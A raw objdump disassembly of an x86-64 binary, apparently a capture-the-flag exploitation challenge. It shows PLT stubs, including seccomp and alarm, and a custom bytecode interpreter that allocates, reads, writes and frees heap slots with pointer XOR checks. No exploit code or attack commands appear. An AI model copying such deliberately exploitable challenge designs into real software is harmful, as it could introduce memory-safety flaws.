    109b:	e9 80 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010a0 <__stack_chk_fail@plt>:
    10a0:	ff 25 f2 2e 00 00    	jmp    QWORD PTR [rip+0x2ef2]        # 3f98 <__cxa_finalize@plt+0x2e78>
    10a6:	68 07 00 00 00       	push   0x7
    10ab:	e9 70 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010b0 <seccomp_release@plt>:
    10b0:	ff 25 ea 2e 00 00    	jmp    QWORD PTR [rip+0x2eea]        # 3fa0 <__cxa_finalize@plt+0x2e80>
    10b6:	68 08 00 00 00       	push   0x8
    10bb:	e9 60 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010c0 <alarm@plt>:
    10c0:	ff 25 e2 2e 00 00    	jmp    QWORD PTR [rip+0x2ee2]        # 3fa8 <__cxa_finalize@plt+0x2e88>
    10c6:	68 09 00 00 00       	push   0x9
    10cb:	e9 50 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010d0 <close@plt>:
    10d0:	ff 25 da 2e 00 00    	jmp    QWORD PTR [rip+0x2eda]        # 3fb0 <__cxa_finalize@plt+0x2e90>
    10d6:	68 0a 00 00 00       	push   0xa
    10db:	e9 40 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010e0 <read@plt>:
    10e0:	ff 25 d2 2e 00 00    	jmp    QWORD PTR [rip+0x2ed2]        # 3fb8 <__cxa_finalize@plt+0x2e98>
    10e6:	68 0b 00 00 00       	push   0xb
    10eb:	e9 30 ff ff ff       	jmp    1020 <free@plt-0x10>

00000000000010f0 <malloc@plt>:
    10f0:	ff 25 ca 2e 00 00    	jmp    QWORD PTR [rip+0x2eca]        # 3fc0 <__cxa_finalize@plt+0x2ea0>
    10f6:	68 0c 00 00 00       	push   0xc
    10fb:	e9 20 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001100 <setvbuf@plt>:
    1100:	ff 25 c2 2e 00 00    	jmp    QWORD PTR [rip+0x2ec2]        # 3fc8 <__cxa_finalize@plt+0x2ea8>
    1106:	68 0d 00 00 00       	push   0xd
    110b:	e9 10 ff ff ff       	jmp    1020 <free@plt-0x10>

0000000000001110 <open@plt>:
    1110:	ff 25 ba 2e 00 00    	jmp    QWORD PTR [rip+0x2eba]        # 3fd0 <__cxa_finalize@plt+0x2eb0>
    1116:	68 0e 00 00 00       	push   0xe
    111b:	e9 00 ff ff ff       	jmp    1020 <free@plt-0x10>

Disassembly of section .plt.got:

0000000000001120 <__cxa_finalize@plt>:
    1120:	ff 25 d2 2e 00 00    	jmp    QWORD PTR [rip+0x2ed2]        # 3ff8 <__cxa_finalize@plt+0x2ed8>
    1126:	66 90                	xchg   ax,ax

Disassembly of section .text:

0000000000001130 <.text>:
    1130:	f3 0f 1e fa          	endbr64
    1134:	31 ed                	xor    ebp,ebp
    1136:	49 89 d1             	mov    r9,rdx
    1139:	5e                   	pop    rsi
    113a:	48 89 e2             	mov    rdx,rsp
    113d:	48 83 e4 f0          	and    rsp,0xfffffffffffffff0
    1141:	50                   	push   rax
    1142:	54                   	push   rsp
    1143:	45 31 c0             	xor    r8d,r8d
    1146:	31 c9                	xor    ecx,ecx
    1148:	48 8d 3d b9 06 00 00 	lea    rdi,[rip+0x6b9]        # 1808 <__cxa_finalize@plt+0x6e8>
    114f:	ff 15 83 2e 00 00    	call   QWORD PTR [rip+0x2e83]        # 3fd8 <__cxa_finalize@plt+0x2eb8>
    1155:	f4                   	hlt
    1156:	66 2e 0f 1f 84 00 00 	cs nop WORD PTR [rax+rax*1+0x0]
    115d:	00 00 00 
    1160:	48 8d 3d a9 2e 00 00 	lea    rdi,[rip+0x2ea9]        # 4010 <__cxa_finalize@plt+0x2ef0>
    1167:	48 8d 05 a2 2e 00 00 	lea    rax,[rip+0x2ea2]        # 4010 <__cxa_finalize@plt+0x2ef0>
    116e:	48 39 f8             	cmp    rax,rdi
    1171:	74 15                	je     1188 <__cxa_finalize@plt+0x68>
    1173:	48 8b 05 66 2e 00 00 	mov    rax,QWORD PTR [rip+0x2e66]        # 3fe0 <__cxa_finalize@plt+0x2ec0>
    117a:	48 85 c0             	test   rax,rax
    117d:	74 09                	je     1188 <__cxa_finalize@plt+0x68>
    117f:	ff e0                	jmp    rax
    1181:	0f 1f 80 00 00 00 00 	nop    DWORD PTR [rax+0x0]
    1188:	c3                   	ret
    1189:	0f 1f 80 00 00 00 00 	nop    DWORD PTR [rax+0x0]
    1190:	48 8d 3d 79 2e 00 00 	lea    rdi,[rip+0x2e79]        # 4010 <__cxa_finalize@plt+0x2ef0>
    1197:	48 8d 35 72 2e 00 00 	lea    rsi,[rip+0x2e72]        # 4010 <__cxa_finalize@plt+0x2ef0>
    119e:	48 29 fe             	sub    rsi,rdi
    11a1:	48 89 f0             	mov    rax,rsi
    11a4:	48 c1 ee 3f          	shr    rsi,0x3f
    11a8:	48 c1 f8 03          	sar    rax,0x3
    11ac:	48 01 c6             	add    rsi,rax
    11af:	48 d1 fe             	sar    rsi,1
    11b2:	74 14                	je     11c8 <__cxa_finalize@plt+0xa8>
    11b4:	48 8b 05 35 2e 00 00 	mov    rax,QWORD PTR [rip+0x2e35]        # 3ff0 <__cxa_finalize@plt+0x2ed0>
    11bb:	48 85 c0             	test   rax,rax
    11be:	74 08                	je     11c8 <__cxa_finalize@plt+0xa8>
    11c0:	ff e0                	jmp    rax
    11c2:	66 0f 1f 44 00 00    	nop    WORD PTR [rax+rax*1+0x0]
    11c8:	c3                   	ret
    11c9:	0f 1f 80 00 00 00 00 	nop    DWORD PTR [rax+0x0]
    11d0:	f3 0f 1e fa          	endbr64
    11d4:	80 3d 6d 2e 00 00 00 	cmp    BYTE PTR [rip+0x2e6d],0x0        # 4048 <stderr@GLIBC_2.2.5+0x8>
    11db:	75 2b                	jne    1208 <__cxa_finalize@plt+0xe8>
    11dd:	55                   	push   rbp
    11de:	48 83 3d 12 2e 00 00 	cmp    QWORD PTR [rip+0x2e12],0x0        # 3ff8 <__cxa_finalize@plt+0x2ed8>
    11e5:	00 
    11e6:	48 89 e5             	mov    rbp,rsp
    11e9:	74 0c                	je     11f7 <__cxa_finalize@plt+0xd7>
    11eb:	48 8b 3d 16 2e 00 00 	mov    rdi,QWORD PTR [rip+0x2e16]        # 4008 <__cxa_finalize@plt+0x2ee8>
    11f2:	e8 29 ff ff ff       	call   1120 <__cxa_finalize@plt>
    11f7:	e8 64 ff ff ff       	call   1160 <__cxa_finalize@plt+0x40>
    11fc:	c6 05 45 2e 00 00 01 	mov    BYTE PTR [rip+0x2e45],0x1        # 4048 <stderr@GLIBC_2.2.5+0x8>
    1203:	5d                   	pop    rbp
    1204:	c3                   	ret
    1205:	0f 1f 00             	nop    DWORD PTR [rax]
    1208:	c3                   	ret
    1209:	0f 1f 80 00 00 00 00 	nop    DWORD PTR [rax+0x0]
    1210:	f3 0f 1e fa          	endbr64
    1214:	e9 77 ff ff ff       	jmp    1190 <__cxa_finalize@plt+0x70>
    1219:	41 55                	push   r13
    121b:	41 54                	push   r12
    121d:	55                   	push   rbp
    121e:	53                   	push   rbx
    121f:	48 83 ec 18          	sub    rsp,0x18
    1223:	64 48 8b 04 25 28 00 	mov    rax,QWORD PTR fs:0x28
    122a:	00 00 
    122c:	48 89 44 24 08       	mov    QWORD PTR [rsp+0x8],rax
    1231:	31 c0                	xor    eax,eax
    1233:	48 85 d2             	test   rdx,rdx
    1236:	74 2e                	je     1266 <__cxa_finalize@plt+0x146>
    1238:	41 89 fc             	mov    r12d,edi
    123b:	49 89 f5             	mov    r13,rsi
    123e:	48 89 d5             	mov    rbp,rdx
    1241:	bb 00 00 00 00       	mov    ebx,0x0
    1246:	48 89 ea             	mov    rdx,rbp
    1249:	48 29 da             	sub    rdx,rbx
    124c:	49 8d 74 1d 00       	lea    rsi,[r13+rbx*1+0x0]
    1251:	44 89 e7             	mov    edi,r12d
    1254:	e8 87 fe ff ff       	call   10e0 <read@plt>
    1259:	48 85 c0             	test   rax,rax
    125c:	7e 23                	jle    1281 <__cxa_finalize@plt+0x161>
    125e:	48 01 c3             	add    rbx,rax
    1261:	48 39 dd             	cmp    rbp,rbx
    1264:	77 e0                	ja     1246 <__cxa_finalize@plt+0x126>
    1266:	48 8b 44 24 08       	mov    rax,QWORD PTR [rsp+0x8]
    126b:	64 48 2b 04 25 28 00 	sub    rax,QWORD PTR fs:0x28
    1272:	00 00 
    1274:	75 15                	jne    128b <__cxa_finalize@plt+0x16b>
    1276:	48 83 c4 18          	add    rsp,0x18
    127a:	5b                   	pop    rbx
    127b:	5d                   	pop    rbp
    127c:	41 5c                	pop    r12
    127e:	41 5d                	pop    r13
    1280:	c3                   	ret
    1281:	bf 00 00 00 00       	mov    edi,0x0
    1286:	e8 c5 fd ff ff       	call   1050 <_exit@plt>
    128b:	e8 10 fe ff ff       	call   10a0 <__stack_chk_fail@plt>
    1290:	53                   	push   rbx
    1291:	48 83 ec 10          	sub    rsp,0x10
    1295:	48 89 fb             	mov    rbx,rdi
    1298:	64 48 8b 04 25 28 00 	mov    rax,QWORD PTR fs:0x28
    129f:	00 00 
    12a1:	48 89 44 24 08       	mov    QWORD PTR [rsp+0x8],rax
    12a6:	31 c0                	xor    eax,eax
    12a8:	e8 e3 fd ff ff       	call   1090 <strlen@plt>
    12ad:	48 89 c2             	mov    rdx,rax
    12b0:	48 89 de             	mov    rsi,rbx
    12b3:	bf 02 00 00 00       	mov    edi,0x2
    12b8:	e8 b3 fd ff ff       	call   1070 <write@plt>
    12bd:	bf 01 00 00 00       	mov    edi,0x1
    12c2:	e8 89 fd ff ff       	call   1050 <_exit@plt>
    12c7:	41 57                	push   r15
    12c9:	41 56                	push   r14
    12cb:	41 55                	push   r13
    12cd:	41 54                	push   r12
    12cf:	55                   	push   rbp
    12d0:	53                   	push   rbx
    12d1:	48 83 ec 28          	sub    rsp,0x28
    12d5:	89 74 24 04          	mov    DWORD PTR [rsp+0x4],esi
    12d9:	64 48 8b 04 25 28 00 	mov    rax,QWORD PTR fs:0x28
    12e0:	00 00 
    12e2:	48 89 44 24 18       	mov    QWORD PTR [rsp+0x18],rax
    12e7:	31 c0                	xor    eax,eax
    12e9:	83 fe 03             	cmp    esi,0x3
    12ec:	0f 86 f2 04 00 00    	jbe    17e4 <__cxa_finalize@plt+0x6c4>
    12f2:	48 89 fd             	mov    rbp,rdi
    12f5:	ba 00 00 00 00       	mov    edx,0x0
    12fa:	41 bc 04 00 00 00    	mov    r12d,0x4
    1300:	4c 8d 35 59 0d 00 00 	lea    r14,[rip+0xd59]        # 2060 <__cxa_finalize@plt+0xf40>
    1307:	4c 8d 3d 72 2d 00 00 	lea    r15,[rip+0x2d72]        # 4080 <stderr@GLIBC_2.2.5+0x40>
    130e:	4c 8d 2d cb 2d 00 00 	lea    r13,[rip+0x2dcb]        # 40e0 <stderr@GLIBC_2.2.5+0xa0>
    1315:	e9 71 04 00 00       	jmp    178b <__cxa_finalize@plt+0x66b>
    131a:	80 fb 0b             	cmp    bl,0xb
    131d:	0f 87 a2 00 00 00    	ja     13c5 <__cxa_finalize@plt+0x2a5>
    1323:	0f b6 d3             	movzx  edx,bl
    1326:	48 8d 04 12          	lea    rax,[rdx+rdx*1]
    132a:	48 8d 34 10          	lea    rsi,[rax+rdx*1]
    132e:	48 c1 e6 05          	shl    rsi,0x5
    1332:	49 c7 44 35 00 01 00 	mov    QWORD PTR [r13+rsi*1+0x0],0x1
    1339:	00 00 
    133b:	48 8d 34 10          	lea    rsi,[rax+rdx*1]
    133f:	48 c1 e6 05          	shl    rsi,0x5
    1343:	83 e1 07             	and    ecx,0x7
    1346:	49 8b 0c cf          	mov    rcx,QWORD PTR [r15+rcx*8]
    134a:	49 89 4c 35 08       	mov    QWORD PTR [r13+rsi*1+0x8],rcx
    134f:	49 c7 44 35 10 00 00 	mov    QWORD PTR [r13+rsi*1+0x10],0x0
    1356:	00 00 
    1358:	49 c7 44 35 18 00 00 	mov    QWORD PTR [r13+rsi*1+0x18],0x0
    135f:	00 00 
    1361:	49 8d 44 35 20       	lea    rax,[r13+rsi*1+0x20]
    1366:	48 c7 00 00 00 00 00 	mov    QWORD PTR [rax],0x0
    136d:	48 c7 40 08 00 00 00 	mov    QWORD PTR [rax+0x8],0x0
    1374:	00 
    1375:	48 c7 40 10 00 00 00 	mov    QWORD PTR [rax+0x10],0x0
    137c:	00 
    137d:	48 c7 40 18 00 00 00 	mov    QWORD PTR [rax+0x18],0x0
    1384:	00 
    1385:	48 c7 40 20 00 00 00 	mov    QWORD PTR [rax+0x20],0x0
    138c:	00 
    138d:	48 c7 40 28 00 00 00 	mov    QWORD PTR [rax+0x28],0x0
    1394:	00 
    1395:	48 c7 40 30 00 00 00 	mov    QWORD PTR [rax+0x30],0x0
    139c:	00 
    139d:	48 c7 40 38 00 00 00 	mov    QWORD PTR [rax+0x38],0x0
    13a4:	00 
    13a5:	48 8d 42 01          	lea    rax,[rdx+0x1]
    13a9:	44 89 e2             	mov    edx,r12d
    13ac:	48 3b 05 0d 2d 00 00 	cmp    rax,QWORD PTR [rip+0x2d0d]        # 40c0 <stderr@GLIBC_2.2.5+0x80>
    13b3:	0f 8e c7 03 00 00    	jle    1780 <__cxa_finalize@plt+0x660>
    13b9:	48 89 05 00 2d 00 00 	mov    QWORD PTR [rip+0x2d00],rax        # 40c0 <stderr@GLIBC_2.2.5+0x80>
    13c0:	e9 bb 03 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    13c5:	48 8d 3d 38 0c 00 00 	lea    rdi,[rip+0xc38]        # 2004 <__cxa_finalize@plt+0xee4>
    13cc:	e8 bf fe ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    13d1:	80 fb 0b             	cmp    bl,0xb
    13d4:	0f 87 92 00 00 00    	ja     146c <__cxa_finalize@plt+0x34c>
    13da:	83 e1 07             	and    ecx,0x7
    13dd:	49 8b 3c cf          	mov    rdi,QWORD PTR [r15+rcx*8]
    13e1:	48 8d 47 ff          	lea    rax,[rdi-0x1]
    13e5:	48 3d 00 20 00 00    	cmp    rax,0x2000
    13eb:	b8 80 00 00 00       	mov    eax,0x80
    13f0:	48 0f 42 c7          	cmovb  rax,rdi
    13f4:	48 89 44 24 08       	mov    QWORD PTR [rsp+0x8],rax
    13f9:	48 89 c7             	mov    rdi,rax
    13fc:	e8 ef fc ff ff       	call   10f0 <malloc@plt>
    1401:	48 89 c2             	mov    rdx,rax
    1404:	48 85 c0             	test   rax,rax
    1407:	74 6f                	je     1478 <__cxa_finalize@plt+0x358>
    1409:	0f b6 cb             	movzx  ecx,bl
    140c:	48 8d 04 09          	lea    rax,[rcx+rcx*1]
    1410:	48 8d 34 08          	lea    rsi,[rax+rcx*1]
    1414:	48 c1 e6 05          	shl    rsi,0x5
    1418:	49 c7 44 35 00 02 00 	mov    QWORD PTR [r13+rsi*1+0x0],0x2
    141f:	00 00 
    1421:	48 8d 34 08          	lea    rsi,[rax+rcx*1]
    1425:	48 c1 e6 05          	shl    rsi,0x5
    1429:	48 8b 7c 24 08       	mov    rdi,QWORD PTR [rsp+0x8]
    142e:	49 89 7c 35 08       	mov    QWORD PTR [r13+rsi*1+0x8],rdi
    1433:	48 8d 34 08          	lea    rsi,[rax+rcx*1]
    1437:	48 c1 e6 05          	shl    rsi,0x5
    143b:	49 89 54 35 10       	mov    QWORD PTR [r13+rsi*1+0x10],rdx
    1440:	48 33 15 19 2c 00 00 	xor    rdx,QWORD PTR [rip+0x2c19]        # 4060 <stderr@GLIBC_2.2.5+0x20>
    1447:	49 89 54 35 18       	mov    QWORD PTR [r13+rsi*1+0x18],rdx
    144c:	48 8d 41 01          	lea    rax,[rcx+0x1]
    1450:	44 89 e2             	mov    edx,r12d
    1453:	48 3b 05 66 2c 00 00 	cmp    rax,QWORD PTR [rip+0x2c66]        # 40c0 <stderr@GLIBC_2.2.5+0x80>
    145a:	0f 8e 20 03 00 00    	jle    1780 <__cxa_finalize@plt+0x660>
    1460:	48 89 05 59 2c 00 00 	mov    QWORD PTR [rip+0x2c59],rax        # 40c0 <stderr@GLIBC_2.2.5+0x80>
    1467:	e9 14 03 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    146c:	48 8d 3d 91 0b 00 00 	lea    rdi,[rip+0xb91]        # 2004 <__cxa_finalize@plt+0xee4>
    1473:	e8 18 fe ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    1478:	bf 01 00 00 00       	mov    edi,0x1
    147d:	e8 ce fb ff ff       	call   1050 <_exit@plt>
    1482:	80 fb 0b             	cmp    bl,0xb
    1485:	77 5a                	ja     14e1 <__cxa_finalize@plt+0x3c1>
    1487:	0f b6 c3             	movzx  eax,bl
    148a:	0f b6 d3             	movzx  edx,bl
    148d:	48 8d 14 52          	lea    rdx,[rdx+rdx*2]
    1491:	48 c1 e2 05          	shl    rdx,0x5
    1495:	49 83 7c 15 00 01    	cmp    QWORD PTR [r13+rdx*1+0x0],0x1
    149b:	75 44                	jne    14e1 <__cxa_finalize@plt+0x3c1>
    149d:	83 e1 07             	and    ecx,0x7
    14a0:	49 8b 14 cf          	mov    rdx,QWORD PTR [r15+rcx*8]
    14a4:	48 8d 4a 08          	lea    rcx,[rdx+0x8]
    14a8:	48 98                	cdqe
    14aa:	48 8d 04 40          	lea    rax,[rax+rax*2]
    14ae:	48 c1 e0 05          	shl    rax,0x5
    14b2:	49 3b 4c 05 08       	cmp    rcx,QWORD PTR [r13+rax*1+0x8]
    14b7:	77 34                	ja     14ed <__cxa_finalize@plt+0x3cd>
    14b9:	0f b6 db             	movzx  ebx,bl
    14bc:	48 8d 04 5b          	lea    rax,[rbx+rbx*2]
    14c0:	48 c1 e0 05          	shl    rax,0x5
    14c4:	48 8d 3d 35 2c 00 00 	lea    rdi,[rip+0x2c35]        # 4100 <stderr@GLIBC_2.2.5+0xc0>
    14cb:	48 01 f8             	add    rax,rdi
    14ce:	83 e6 07             	and    esi,0x7
    14d1:	49 8b 0c f7          	mov    rcx,QWORD PTR [r15+rsi*8]
    14d5:	48 89 0c 10          	mov    QWORD PTR [rax+rdx*1],rcx
    14d9:	44 89 e2             	mov    edx,r12d
    14dc:	e9 9f 02 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    14e1:	48 8d 3d 21 0b 00 00 	lea    rdi,[rip+0xb21]        # 2009 <__cxa_finalize@plt+0xee9>
    14e8:	e8 a3 fd ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    14ed:	48 8d 3d 19 0b 00 00 	lea    rdi,[rip+0xb19]        # 200d <__cxa_finalize@plt+0xeed>
    14f4:	e8 97 fd ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    14f9:	80 f9 0b             	cmp    cl,0xb
    14fc:	77 5a                	ja     1558 <__cxa_finalize@plt+0x438>
    14fe:	0f b6 c1             	movzx  eax,cl
    1501:	0f b6 d1             	movzx  edx,cl
    1504:	48 8d 14 52          	lea    rdx,[rdx+rdx*2]
    1508:	48 c1 e2 05          	shl    rdx,0x5
    150c:	49 83 7c 15 00 01    	cmp    QWORD PTR [r13+rdx*1+0x0],0x1
    1512:	75 44                	jne    1558 <__cxa_finalize@plt+0x438>
    1514:	83 e6 07             	and    esi,0x7
    1517:	49 8b 14 f7          	mov    rdx,QWORD PTR [r15+rsi*8]
    151b:	48 8d 72 08          	lea    rsi,[rdx+0x8]
    151f:	48 98                	cdqe
    1521:	48 8d 04 40          	lea    rax,[rax+rax*2]
    1525:	48 c1 e0 05          	shl    rax,0x5
    1529:	49 3b 74 05 08       	cmp    rsi,QWORD PTR [r13+rax*1+0x8]
    152e:	77 34                	ja     1564 <__cxa_finalize@plt+0x444>
    1530:	83 e3 07             	and    ebx,0x7
    1533:	0f b6 c9             	movzx  ecx,cl
    1536:	48 8d 04 49          	lea    rax,[rcx+rcx*2]
    153a:	48 c1 e0 05          	shl    rax,0x5
    153e:	48 8d 3d bb 2b 00 00 	lea    rdi,[rip+0x2bbb]        # 4100 <stderr@GLIBC_2.2.5+0xc0>
    1545:	48 01 f8             	add    rax,rdi
    1548:	48 8b 04 10          	mov    rax,QWORD PTR [rax+rdx*1]
    154c:	49 89 04 df          	mov    QWORD PTR [r15+rbx*8],rax
    1550:	44 89 e2             	mov    edx,r12d
    1553:	e9 28 02 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    1558:	48 8d 3d b3 0a 00 00 	lea    rdi,[rip+0xab3]        # 2012 <__cxa_finalize@plt+0xef2>
    155f:	e8 2c fd ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    1564:	48 8d 3d ab 0a 00 00 	lea    rdi,[rip+0xaab]        # 2016 <__cxa_finalize@plt+0xef6>
    156b:	e8 20 fd ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    1570:	80 fb 0b             	cmp    bl,0xb
    1573:	77 72                	ja     15e7 <__cxa_finalize@plt+0x4c7>
    1575:	0f b6 d3             	movzx  edx,bl
    1578:	0f b6 db             	movzx  ebx,bl
    157b:	48 8d 04 5b          	lea    rax,[rbx+rbx*2]
    157f:	48 c1 e0 05          	shl    rax,0x5
    1583:	49 83 7c 05 00 02    	cmp    QWORD PTR [r13+rax*1+0x0],0x2
    1589:	75 5c                	jne    15e7 <__cxa_finalize@plt+0x4c7>
    158b:	4c 63 c2             	movsxd r8,edx
    158e:	4b 8d 04 00          	lea    rax,[r8+r8*1]
    1592:	4a 8d 3c 00          	lea    rdi,[rax+r8*1]
    1596:	48 c1 e7 05          	shl    rdi,0x5
    159a:	49 8b 7c 3d 10       	mov    rdi,QWORD PTR [r13+rdi*1+0x10]
    159f:	4c 01 c0             	add    rax,r8
    15a2:	48 c1 e0 05          	shl    rax,0x5
    15a6:	49 89 f8             	mov    r8,rdi
    15a9:	4c 33 05 b0 2a 00 00 	xor    r8,QWORD PTR [rip+0x2ab0]        # 4060 <stderr@GLIBC_2.2.5+0x20>
    15b0:	4d 39 44 05 18       	cmp    QWORD PTR [r13+rax*1+0x18],r8
    15b5:	75 3c                	jne    15f3 <__cxa_finalize@plt+0x4d3>
    15b7:	83 e1 07             	and    ecx,0x7
    15ba:	49 8b 0c cf          	mov    rcx,QWORD PTR [r15+rcx*8]
    15be:	4c 8d 41 08          	lea    r8,[rcx+0x8]
    15c2:	48 63 c2             	movsxd rax,edx
    15c5:	48 8d 04 40          	lea    rax,[rax+rax*2]
    15c9:	48 c1 e0 05          	shl    rax,0x5
    15cd:	4d 3b 44 05 08       	cmp    r8,QWORD PTR [r13+rax*1+0x8]
    15d2:	77 2b                	ja     15ff <__cxa_finalize@plt+0x4df>
    15d4:	83 e6 07             	and    esi,0x7
    15d7:	49 8b 04 f7          	mov    rax,QWORD PTR [r15+rsi*8]
    15db:	48 89 04 0f          	mov    QWORD PTR [rdi+rcx*1],rax
    15df:	44 89 e2             	mov    edx,r12d
    15e2:	e9 99 01 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    15e7:	48 8d 3d 2d 0a 00 00 	lea    rdi,[rip+0xa2d]        # 201b <__cxa_finalize@plt+0xefb>
    15ee:	e8 9d fc ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    15f3:	48 8d 3d 26 0a 00 00 	lea    rdi,[rip+0xa26]        # 2020 <__cxa_finalize@plt+0xf00>
    15fa:	e8 91 fc ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    15ff:	48 8d 3d 1e 0a 00 00 	lea    rdi,[rip+0xa1e]        # 2024 <__cxa_finalize@plt+0xf04>
    1606:	e8 85 fc ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    160b:	80 f9 0b             	cmp    cl,0xb
    160e:	77 72                	ja     1682 <__cxa_finalize@plt+0x562>
    1610:	0f b6 d1             	movzx  edx,cl
    1613:	0f b6 c9             	movzx  ecx,cl
    1616:	48 8d 04 49          	lea    rax,[rcx+rcx*2]
    161a:	48 c1 e0 05          	shl    rax,0x5
    161e:	49 83 7c 05 00 02    	cmp    QWORD PTR [r13+rax*1+0x0],0x2
    1624:	75 5c                	jne    1682 <__cxa_finalize@plt+0x562>
    1626:	48 63 fa             	movsxd rdi,edx
    1629:	48 8d 04 3f          	lea    rax,[rdi+rdi*1]
    162d:	48 8d 0c 38          	lea    rcx,[rax+rdi*1]
    1631:	48 c1 e1 05          	shl    rcx,0x5
    1635:	49 8b 4c 0d 10       	mov    rcx,QWORD PTR [r13+rcx*1+0x10]
    163a:	48 01 f8             	add    rax,rdi
    163d:	48 c1 e0 05          	shl    rax,0x5
    1641:	48 89 cf             	mov    rdi,rcx
    1644:	48 33 3d 15 2a 00 00 	xor    rdi,QWORD PTR [rip+0x2a15]        # 4060 <stderr@GLIBC_2.2.5+0x20>
    164b:	49 39 7c 05 18       	cmp    QWORD PTR [r13+rax*1+0x18],rdi
    1650:	75 3c                	jne    168e <__cxa_finalize@plt+0x56e>
    1652:	83 e6 07             	and    esi,0x7
    1655:	49 8b 34 f7          	mov    rsi,QWORD PTR [r15+rsi*8]
    1659:	48 8d 7e 08          	lea    rdi,[rsi+0x8]
    165d:	48 63 c2             	movsxd rax,edx
    1660:	48 8d 04 40          	lea    rax,[rax+rax*2]
    1664:	48 c1 e0 05          	shl    rax,0x5
    1668:	49 3b 7c 05 08       	cmp    rdi,QWORD PTR [r13+rax*1+0x8]
    166d:	77 2b                	ja     169a <__cxa_finalize@plt+0x57a>
    166f:	48 8b 04 31          	mov    rax,QWORD PTR [rcx+rsi*1]
    1673:	83 e3 07             	and    ebx,0x7
    1676:	49 89 04 df          	mov    QWORD PTR [r15+rbx*8],rax
    167a:	44 89 e2             	mov    edx,r12d
    167d:	e9 fe 00 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    1682:	48 8d 3d 92 09 00 00 	lea    rdi,[rip+0x992]        # 201b <__cxa_finalize@plt+0xefb>
    1689:	e8 02 fc ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    168e:	48 8d 3d 8b 09 00 00 	lea    rdi,[rip+0x98b]        # 2020 <__cxa_finalize@plt+0xf00>
    1695:	e8 f6 fb ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    169a:	48 8d 3d 83 09 00 00 	lea    rdi,[rip+0x983]        # 2024 <__cxa_finalize@plt+0xf04>
    16a1:	e8 ea fb ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    16a6:	0f b6 c1             	movzx  eax,cl
    16a9:	48 3b 05 10 2a 00 00 	cmp    rax,QWORD PTR [rip+0x2a10]        # 40c0 <stderr@GLIBC_2.2.5+0x80>
    16b0:	7d 2d                	jge    16df <__cxa_finalize@plt+0x5bf>
    16b2:	40 80 fe 03          	cmp    sil,0x3
    16b6:	77 27                	ja     16df <__cxa_finalize@plt+0x5bf>
    16b8:	83 e3 07             	and    ebx,0x7
    16bb:	40 0f b6 f6          	movzx  esi,sil
    16bf:	0f b6 c9             	movzx  ecx,cl
    16c2:	48 8d 04 49          	lea    rax,[rcx+rcx*2]
    16c6:	48 c1 e0 05          	shl    rax,0x5
    16ca:	48 8d 04 f0          	lea    rax,[rax+rsi*8]
    16ce:	49 8b 44 05 00       	mov    rax,QWORD PTR [r13+rax*1+0x0]
    16d3:	49 89 04 df          	mov    QWORD PTR [r15+rbx*8],rax
    16d7:	44 89 e2             	mov    edx,r12d
    16da:	e9 a1 00 00 00       	jmp    1780 <__cxa_finalize@plt+0x660>
    16df:	48 8d 3d 44 09 00 00 	lea    rdi,[rip+0x944]        # 202a <__cxa_finalize@plt+0xf0a>
    16e6:	e8 a5 fb ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    16eb:	80 fb 0b             	cmp    bl,0xb
    16ee:	77 4d                	ja     173d <__cxa_finalize@plt+0x61d>
    16f0:	0f b6 d3             	movzx  edx,bl
    16f3:	0f b6 db             	movzx  ebx,bl
    16f6:	48 8d 04 5b          	lea    rax,[rbx+rbx*2]
    16fa:	48 c1 e0 05          	shl    rax,0x5
    16fe:	49 83 7c 05 00 02    	cmp    QWORD PTR [r13+rax*1+0x0],0x2
    1704:	75 37                	jne    173d <__cxa_finalize@plt+0x61d>
    1706:	48 63 da             	movsxd rbx,edx
    1709:	48 8d 04 1b          	lea    rax,[rbx+rbx*1]
    170d:	48 89 44 24 08       	mov    QWORD PTR [rsp+0x8],rax
    1712:	48 01 d8             	add    rax,rbx
    1715:	48 c1 e0 05          	shl    rax,0x5
    1719:	49 8b 7c 05 10       	mov    rdi,QWORD PTR [r13+rax*1+0x10]
    171e:	e8 0d f9 ff ff       	call   1030 <free@plt>
    1723:	48 8b 44 24 08       	mov    rax,QWORD PTR [rsp+0x8]
    1728:	48 01 d8             	add    rax,rbx
    172b:	48 c1 e0 05          	shl    rax,0x5
    172f:	49 c7 44 05 00 00 00 	mov    QWORD PTR [r13+rax*1+0x0],0x0
    1736:	00 00 
    1738:	44 89 e2             	mov    edx,r12d
    173b:	eb 43                	jmp    1780 <__cxa_finalize@plt+0x660>
    173d:	48 8d 3d ec 08 00 00 	lea    rdi,[rip+0x8ec]        # 2030 <__cxa_finalize@plt+0xf10>
    1744:	e8 47 fb ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    1749:	83 c2 0c             	add    edx,0xc
    174c:	3b 54 24 04          	cmp    edx,DWORD PTR [rsp+0x4]
    1750:	0f 87 8e 00 00 00    	ja     17e4 <__cxa_finalize@plt+0x6c4>
    1756:	45 89 e4             	mov    r12d,r12d
    1759:	4a 8b 44 25 00       	mov    rax,QWORD PTR [rbp+r12*1+0x0]
    175e:	83 e3 07             	and    ebx,0x7
    1761:	49 89 04 df          	mov    QWORD PTR [r15+rbx*8],rax
    1765:	eb 19                	jmp    1780 <__cxa_finalize@plt+0x660>
    1767:	83 e3 07             	and    ebx,0x7
    176a:	49 8d 34 df          	lea    rsi,[r15+rbx*8]
